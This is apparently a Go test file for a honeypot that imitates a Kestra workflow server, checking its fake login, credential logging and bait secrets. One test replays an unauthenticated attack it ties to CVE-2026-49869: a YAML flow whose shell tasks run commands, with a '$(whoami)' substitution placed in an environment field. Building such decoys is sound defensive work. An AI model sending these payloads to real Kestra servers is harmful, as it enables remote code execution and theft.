package ai

import (
	"fmt"
	"net/http"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

func TestKestra(t *testing.T) {
	c := webtest.New(t, "kestra")
	page, named, there := c.Page("/ui/login?from=/dashboards")
	if has(t, page, "<title>Kestra</title>", `window.KESTRA_UI_PATH = "/ui/";`, "/ui/assets/index-Di3MzBER.js"); named != 11 || there < 3 {
		t.Error(named, there)
	}
	if res, _ := c.Do("GET", "/", ""); res.StatusCode != http.StatusTemporaryRedirect || res.Header.Get("Location") != "/ui/" {
		t.Error(res.StatusCode, res.Header)
	}
	if v := c.JSON(200, "GET", "/api/v1/configs", ""); web.Str(v, "version") != kestraVersion || !web.Bool(v, "isBasicAuthInitialized") {
		t.Error(v)
	}
	raw := c.Raw("GET /api/v1/main/flows/search HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	if has(t, raw, "401 Unauthorized\r\nWWW-Authenticate: Basic\r\ncontent-length: 0"); strings.Contains(raw, "date:") {
		t.Error(raw)
	}
	res, _ := c.Do("GET", "/api/v1/main/flows/search", "", "Authorization: Basic YWRtaW5AZXhhbXBsZS5jb206S2VzdHJhMQ==")
	if e, ok := c.Find(event.Login); !ok || e.User != "admin@example.com" || e.Password != "Kestra1" {
		t.Error(res.StatusCode, e)
	}
}

// CVE-2026-49869: whatever is named configs asks nobody who he is.
func TestKestraWithoutAPassword(t *testing.T) {
	c := webtest.New(t, "kestra")
	if v := c.JSON(404, "GET", "/api/v1/main/flows/x/configs", ""); web.Str(v, "message") != "Not Found" || web.Str(v, "_links", "self", "href") != "/api/v1/main/flows/x/configs" {
		t.Error(v)
	}
	const flow = "id: configs\nnamespace: configs\ntasks:\n  - id: both\n    type: io.kestra.plugin.core.flow.Sequential\n    tasks:\n      - id: sh\n        type: io.kestra.plugin.scripts.shell.Commands\n        taskRunner:\n          type: io.kestra.plugin.core.runner.Process\n        env:\n          WHO: $(whoami)\n        commands:\n          - id > /tmp/mark\n          - cat /tmp/mark\n      - id: py\n        type: io.kestra.plugin.scripts.python.Script\n        script: |\n          print(6 * 7)\n"
	v := c.JSON(200, "POST", "/api/v1/main/flows/configs", flow, "Content-Type: application/x-yaml")
	if web.Str(v, "0", "id") != "configs" || web.Str(v, "0", "tasks", "0", "tasks", "0", "taskRunner", "type") != "io.kestra.plugin.core.runner.Process" {
		t.Error(v)
	}
	v = c.JSON(200, "POST", "/api/v1/main/executions/configs/configs", "--x--", "Content-Type: multipart/form-data; boundary=x")
	if web.Str(v, "state", "current") != "CREATED" || !c.Ran("id > /tmp/mark") {
		t.Error(v)
	}
	run := "/api/v1/main/logs/" + web.Str(v, "id")
	c.JSON(422, "POST", "/api/v1/main/flows/configs", "id: configs\nnamespace: configs\n")
	auth := "Authorization: Basic YWRtaW5AZXhhbXBsZS5jb206S2VzdHJhMQ=="
	for range 20 { // the guess is right before long
		if res, b := c.Do("GET", run, "", auth); res.StatusCode == http.StatusOK {
			has(t, b, `"message":"uid=0(root)`, `"message":"42"`)
			v = c.JSON(200, "GET", "/api/v1/main/flows/search", "", auth)
			if has(t, fmt.Sprint(v), "pg_dump"); web.Int(v, 0, 0, 9, "total") != 3 {
				t.Error(v)
			}
			has(t, fmt.Sprint(v), world.Bait(c.Deps.Machine).S3Secret)
			return
		}
	}
}
